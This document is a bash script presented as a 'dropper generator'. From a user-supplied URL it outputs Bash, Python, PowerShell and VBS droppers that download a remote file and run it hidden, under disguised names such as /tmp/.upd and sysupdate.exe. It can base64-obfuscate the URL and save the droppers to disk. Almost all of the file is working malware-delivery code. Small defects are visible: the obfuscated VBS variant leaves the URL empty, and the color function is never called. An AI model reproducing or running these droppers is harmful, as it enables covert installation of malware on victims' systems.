#!/bin/bash
# Dropper Generator - Creates payload droppers

SCRIPT_DIR="$(dirname "$0")"
BANNER="
\033[1;34m  ╔══════════════════════════════════════╗
\033[1;34m  ║       DROPPER GENERATOR             ║
\033[1;34m  ║     BLACKHELIX PAYLOAD FACTORY        ║
\033[1;34m  ╚══════════════════════════════════════╝\033[0m
"

colors() {
    RED='\033[0;31m'
    GREEN='\033[0;32m'
    YELLOW='\033[1;33m'
    BLUE='\033[0;34m'
    NC='\033[0m'
}

b64_encode() {
    echo -n "$1" | base64 -w0 2>/dev/null || echo -n "$1" | base64 2>/dev/null
}

generate_bash_dropper() {
    URL=$1
    OBF=$2
    echo -e "${YELLOW}[*] Bash dropper:${NC}"
    if [[ "$OBF" == "y" ]]; then
        B64URL=$(b64_encode "$URL")
        echo '#!/bin/bash'
        echo 'echo '"$B64URL"' | base64 -d | xargs -I{} bash -c "curl -s {} -o /tmp/.upd || wget -q {} -O /tmp/.upd"'
        echo 'chmod +x /tmp/.upd && /tmp/.upd &'
        echo ""
    else
        cat << BASHDROP
#!/bin/bash
# Bash dropper
URL="$URL"
if command -v curl &>/dev/null; then
    curl -s "\$URL" -o /tmp/.upd
elif command -v wget &>/dev/null; then
    wget -q "\$URL" -O /tmp/.upd
else
    exec 3<>/dev/tcp/\$(echo \$URL | cut -d/ -f3 | cut -d: -f1)/443
    echo -e "GET \$URL HTTP/1.1\r\nHost: \$(echo \$URL | cut -d/ -f3)\r\nConnection: close\r\n\r\n" >&3
    cat <&3 > /tmp/.upd 2>/dev/null
    exec 3>&-
fi
chmod +x /tmp/.upd
nohup /tmp/.upd >/dev/null 2>&1 &
BASHDROP
        echo ""
    fi
}

generate_python_dropper() {
    URL=$1
    OBF=$2
    echo -e "${YELLOW}[*] Python dropper:${NC}"
    if [[ "$OBF" == "y" ]]; then
        B64URL=$(b64_encode "$URL")
        cat << PYOBF
#!/usr/bin/env python3
import base64, os, urllib.request, sys, subprocess, tempfile
url = base64.b64decode("$B64URL").decode()
try:
    data = urllib.request.urlopen(url, timeout=10).read()
    path = "/tmp/.sysd" if os.name != "nt" else os.environ["TEMP"] + "\\sysd.exe"
    with open(path, "wb") as f: f.write(data)
    os.chmod(path, 0o755)
    subprocess.Popen([path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
except: sys.exit(1)
PYOBF
        echo ""
    else
        cat << PYDROP
#!/usr/bin/env python3
import urllib.request, os, sys, subprocess, tempfile
url = "$URL"
try:
    data = urllib.request.urlopen(url, timeout=10).read()
    path = "/tmp/.sysd" if os.name != "nt" else os.environ["TEMP"] + "\\sysd.exe"
    with open(path, "wb") as f: f.write(data)
    os.chmod(path, 0o755)
    subprocess.Popen([path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
except: sys.exit(1)
PYDROP
        echo ""
    fi
}

generate_powershell_dropper() {
    URL=$1
    OBF=$2
    echo -e "${YELLOW}[*] PowerShell dropper:${NC}"
    if [[ "$OBF" == "y" ]]; then
        B64URL=$(b64_encode "$URL")
        cat << PSOBF
\$b64url = "$B64URL"
\$url = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String(\$b64url))
\$tmp = [System.IO.Path]::GetTempFileName() + ".exe"
(New-Object System.Net.WebClient).DownloadFile(\$url, \$tmp)
Start-Process -WindowStyle Hidden -FilePath \$tmp
PSOBF
        echo ""
    else
        cat << PSDROP
\$url = "$URL"
\$tmp = [System.IO.Path]::GetTempFileName() + ".exe"
(New-Object System.Net.WebClient).DownloadFile(\$url, \$tmp)
Start-Process -WindowStyle Hidden -FilePath \$tmp
PSDROP
        echo ""
    fi
}

generate_vbs_dropper() {
    URL=$1
    OBF=$2
    echo -e "${YELLOW}[*] VBS dropper:${NC}"
    if [[ "$OBF" == "y" ]]; then
        B64URL=$(b64_encode "$URL")
        cat << VBSOBF
Dim b64, url, tmp, fso, http
b64 = "$B64URL"
url = ""
Set fso = CreateObject("Scripting.FileSystemObject")
tmp = fso.GetSpecialFolder(2) & "\sysupdate.exe"
Set http = CreateObject("MSXML2.XMLHTTP")
http.Open "GET", url, False
http.Send
Set bs = CreateObject("ADODB.Stream")
bs.Type = 1
bs.Open
bs.Write http.ResponseBody
bs.SaveToFile tmp, 2
bs.Close
CreateObject("WScript.Shell").Run tmp, 0, False
VBSOBF
        echo ""
    else
        cat << VBSDROP
Dim url, tmp, fso, http
url = "$URL"
Set fso = CreateObject("Scripting.FileSystemObject")
tmp = fso.GetSpecialFolder(2) & "\sysupdate.exe"
Set http = CreateObject("MSXML2.XMLHTTP")
http.Open "GET", url, False
http.Send
Set bs = CreateObject("ADODB.Stream")
bs.Type = 1
bs.Open
bs.Write http.ResponseBody
bs.SaveToFile tmp, 2
bs.Close
CreateObject("WScript.Shell").Run tmp, 0, False
VBSDROP
        echo ""
    fi
}

generate_all() {
    URL=$1
    OBF=$2
    echo -e "\n${GREEN}════════════════════════════════════════════════${NC}"
    echo -e "${GREEN}  DROPPER PAYLOADS  |  URL: $URL${NC}"
    echo -e "${GREEN}  Base64 Obfuscation: $([ $OBF == 'y' ] && echo 'ON' || echo 'OFF')${NC}"
    echo -e "${GREEN}════════════════════════════════════════════════${NC}\n"
    generate_bash_dropper $URL $OBF
    echo "─────────────────────────────────────────────"
    generate_python_dropper $URL $OBF
    echo "─────────────────────────────────────────────"
    generate_powershell_dropper $URL $OBF
    echo "─────────────────────────────────────────────"
    generate_vbs_dropper $URL $OBF
}

save_payload() {
    URL=$1
    OBF=$2
    read -p $'\033[1;33m[*] Save droppers to files? (y/n): \033[0m' SAVE
    if [[ "$SAVE" == "y" || "$SAVE" == "Y" ]]; then
        if [[ "$OBF" == "y" ]]; then
            B64URL=$(b64_encode "$URL")
            # Bash
            echo '#!/bin/bash' > "dropper.sh"
            echo 'echo '"$B64URL"' | base64 -d | xargs -I{} bash -c "curl -s {} -o /tmp/.upd || wget -q {} -O /tmp/.upd"' >> "dropper.sh"
            echo 'chmod +x /tmp/.upd && /tmp/.upd &' >> "dropper.sh"
            chmod +x "dropper.sh" 2>/dev/null
            echo -e "${GREEN}[+] Saved: dropper.sh (obfuscated)${NC}"

            # Python
            cat > "dropper.py" << PYOBF
#!/usr/bin/env python3
import base64, os, urllib.request, sys, subprocess
url = base64.b64decode("$B64URL").decode()
try:
    data = urllib.request.urlopen(url, timeout=10).read()
    path = "/tmp/.sysd" if os.name != "nt" else os.environ["TEMP"] + "\\sysd.exe"
    with open(path, "wb") as f: f.write(data)
    os.chmod(path, 0o755)
    subprocess.Popen([path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
except: sys.exit(1)
PYOBF
            chmod +x "dropper.py" 2>/dev/null
            echo -e "${GREEN}[+] Saved: dropper.py (obfuscated)${NC}"

            # PowerShell
            cat > "dropper.ps1" << PSOBF
\$b64url = "$B64URL"
\$url = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String(\$b64url))
\$tmp = [System.IO.Path]::GetTempFileName() + ".exe"
(New-Object System.Net.WebClient).DownloadFile(\$url, \$tmp)
Start-Process -WindowStyle Hidden -FilePath \$tmp
PSOBF
            echo -e "${GREEN}[+] Saved: dropper.ps1 (obfuscated)${NC}"

            # VBS
            cat > "dropper.vbs" << VBSOBF
Dim b64, url, tmp, fso, http
b64 = "$B64URL"
url = ""
Set fso = CreateObject("Scripting.FileSystemObject")
tmp = fso.GetSpecialFolder(2) & "\sysupdate.exe"
Set http = CreateObject("MSXML2.XMLHTTP")
http.Open "GET", url, False
http.Send
Set bs = CreateObject("ADODB.Stream")
bs.Type = 1
bs.Open
bs.Write http.ResponseBody
bs.SaveToFile tmp, 2
bs.Close
CreateObject("WScript.Shell").Run tmp, 0, False
VBSOBF
            echo -e "${GREEN}[+] Saved: dropper.vbs (obfuscated)${NC}"
        else
            # Bash
            cat > "dropper.sh" << BASHDROP
#!/bin/bash
URL="$URL"
if command -v curl &>/dev/null; then
    curl -s "\$URL" -o /tmp/.upd
elif command -v wget &>/dev/null; then
    wget -q "\$URL" -O /tmp/.upd
else
    exec 3<>/dev/tcp/\$(echo \$URL | cut -d/ -f3 | cut -d: -f1)/443
    echo -e "GET \$URL HTTP/1.1\r\nHost: \$(echo \$URL | cut -d/ -f3)\r\nConnection: close\r\n\r\n" >&3
    cat <&3 > /tmp/.upd 2>/dev/null
    exec 3>&-
fi
chmod +x /tmp/.upd
nohup /tmp/.upd >/dev/null 2>&1 &
BASHDROP
            chmod +x "dropper.sh" 2>/dev/null
            echo -e "${GREEN}[+] Saved: dropper.sh${NC}"

            # Python
            cat > "dropper.py" << PYDROP
#!/usr/bin/env python3
import urllib.request, os, sys, subprocess
url = "$URL"
try:
    data = urllib.request.urlopen(url, timeout=10).read()
    path = "/tmp/.sysd" if os.name != "nt" else os.environ["TEMP"] + "\\sysd.exe"
    with open(path, "wb") as f: f.write(data)
    os.chmod(path, 0o755)
    subprocess.Popen([path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
except: sys.exit(1)
PYDROP
            chmod +x "dropper.py" 2>/dev/null
            echo -e "${GREEN}[+] Saved: dropper.py${NC}"

            # PowerShell
            cat > "dropper.ps1" << PSDROP
\$url = "$URL"
\$tmp = [System.IO.Path]::GetTempFileName() + ".exe"
(New-Object System.Net.WebClient).DownloadFile(\$url, \$tmp)
Start-Process -WindowStyle Hidden -FilePath \$tmp
PSDROP
            echo -e "${GREEN}[+] Saved: dropper.ps1${NC}"

            # VBS
            cat > "dropper.vbs" << VBSDROP
Dim url, tmp, fso, http
url = "$URL"
Set fso = CreateObject("Scripting.FileSystemObject")
tmp = fso.GetSpecialFolder(2) & "\sysupdate.exe"
Set http = CreateObject("MSXML2.XMLHTTP")
http.Open "GET", url, False
http.Send
Set bs = CreateObject("ADODB.Stream")
bs.Type = 1
bs.Open
bs.Write http.ResponseBody
bs.SaveToFile tmp, 2
bs.Close
CreateObject("WScript.Shell").Run tmp, 0, False
VBSDROP
            echo -e "${GREEN}[+] Saved: dropper.vbs${NC}"
        fi
    fi
}

main() {
    echo -e "$BANNER"
    read -p $'\033[1;36m[*] Payload URL: \033[0m' URL
    read -p $'\033[1;36m[*] Base64 obfuscation? (y/n): \033[0m' OBF
    if [[ -z "$URL" ]]; then
        echo -e "${RED}[-] URL required${NC}"
        exit 1
    fi
    if [[ "$OBF" != "y" && "$OBF" != "Y" ]]; then
        OBF="n"
    else
        OBF="y"
    fi
    generate_all $URL $OBF
    save_payload $URL $OBF
}

main
